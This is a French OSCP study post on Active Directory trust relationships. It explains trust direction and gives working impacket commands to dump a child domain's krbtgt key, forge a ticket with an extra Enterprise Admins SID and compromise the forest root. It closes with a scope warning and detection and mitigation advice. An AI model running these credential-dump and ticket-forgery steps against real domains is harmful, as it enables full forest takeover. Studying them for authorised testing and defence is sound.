---
lang: fr
title: "Approbations Active Directory : d'un domaine à l'autre"
permalink: /posts/active-directory-trusts-between-domains/
date: 2026-12-27 14:10:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, trusts, kerberos]
description: "Lire le sens d'une approbation à l'endroit, savoir pourquoi un domaine enfant vaut toute la forêt, et ce qui reste entre forêts."
---

## Quand l'utiliser

Quand un domaine a un voisin : un parent, un enfant, un partenaire, ou une société rachetée l'an dernier.

## Commandes rapides

```bash
bloodyAD -d dev.corp.local --host dc02.dev.corp.local -u user -p 'password' get trusts
nxc ldap 10.10.20.10 -u user -p 'password' -M enum_trusts
```

## Comment ça marche

### Le sens

« A approuve B » veut dire que les utilisateurs **de B** peuvent accéder aux ressources **de A**. L'accès va dans le sens contraire de la confiance. Retenez-le avec une maison : si je vous fais confiance, c'est vous qui entrez chez moi.

Une approbation donne une possibilité de s'authentifier, pas des droits. Un utilisateur de l'autre côté a ce qu'ont les *Authenticated Users*, plus ce que quelqu'un lui a donné.

| Approbation | Où | SID supplémentaires |
|---|---|---|
| parent et enfant, racine d'arbre | même forêt | acceptés |
| externe | entre deux domaines | filtrés |
| de forêt | entre deux forêts | filtrés |

Cette dernière colonne décide de tout.

### Dans une forêt : de l'enfant à la racine

Un ticket contient la liste des groupes de l'utilisateur, sous forme de SID. Dans une forêt, un domaine accepte les SID d'un autre. Qui contrôle le domaine enfant peut donc inscrire *Enterprise Admins* du domaine racine (numéro 519) dans un ticket.

Récupérez la clé de l'enfant, puis le SID des deux domaines :

```bash
impacket-secretsdump -just-dc-user krbtgt dev.corp.local/admin:'password'@dc02.dev.corp.local
impacket-lookupsid dev.corp.local/admin:'password'@dc02.dev.corp.local 0
impacket-lookupsid dev.corp.local/admin:'password'@dc01.corp.local 0
```

Forgez le ticket, puis utilisez-le sur la racine :

```bash
impacket-ticketer -aesKey <CHILD_KRBTGT_AES256> -domain dev.corp.local -domain-sid <CHILD_SID> \
  -extra-sid <ROOT_SID>-519 -user-id 500 -duration 10 administrator
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass -just-dc-user 'CORP/krbtgt' \
  dev.corp.local/administrator@dc01.corp.local
```

Impacket propose `raiseChild.py`, qui enchaîne ces étapes. Faites-les d'abord à la main : vous saurez laquelle a échoué.

La conclusion mérite d'être écrite en toutes lettres dans un rapport : **la frontière de sécurité est la forêt, pas le domaine**. Isoler une filiale dans un domaine enfant ne protège pas les autres.

### Entre deux forêts

Les SID sont filtrés, donc la méthode précédente ne marche pas. Il reste ce que les administrateurs ont configuré :

- des membres extérieurs dans des groupes locaux ;
- des droits donnés sur des objets, visibles dans BloodHound si les deux domaines sont collectés ;
- le même mot de passe des deux côtés.

```bash
ldapsearch -x -LLL -H ldap://dc01.corp.local -D 'user@corp.local' -W \
  -b "CN=ForeignSecurityPrincipals,DC=corp,DC=local" "(memberOf=*)" cn memberOf
```

## Erreurs fréquentes

- **Lire le sens à l'envers.** La première cause de temps perdu.
- **Utiliser 512 au lieu de 519.** *Domain Admins* couvre un seul domaine. De plus, *Enterprise Admins* n'existe que dans le domaine **racine**.
- **Le DNS.** Chaque domaine a ses propres contrôleurs. Ajoutez tous les noms, et vérifiez que les deux se résolvent.
- **Un utilisateur inventé dans le ticket.** Les contrôleurs vérifient depuis 2022, voir [les tickets forgés](/posts/golden-and-silver-tickets/).
- **Sortir du périmètre.** Le domaine voisin appartient peut-être à une autre société. Demandez avant de traverser.

## Détection et atténuation

- Traiter chaque domaine d'une forêt au même niveau que la racine. Pour une vraie isolation, séparer les forêts.
- Garder le filtrage des SID entre forêts, et activer l'authentification sélective pour les partenaires.
- Retirer les approbations qui ne servent plus, et revoir les membres extérieurs une fois par an.
- Alerter sur un ticket ou une connexion dont la liste de SID contient *Enterprise Admins* pour un compte d'un domaine enfant (événements 4627 et 4769).

## Références

- [Fonctionnement des approbations (Microsoft)](https://learn.microsoft.com/entra/identity/domain-services/concepts-forest-trust)
- [MITRE ATT&CK T1482 : Domain Trust Discovery](https://attack.mitre.org/techniques/T1482/)
- [MITRE ATT&CK T1134.005 : SID-History Injection](https://attack.mitre.org/techniques/T1134/005/)
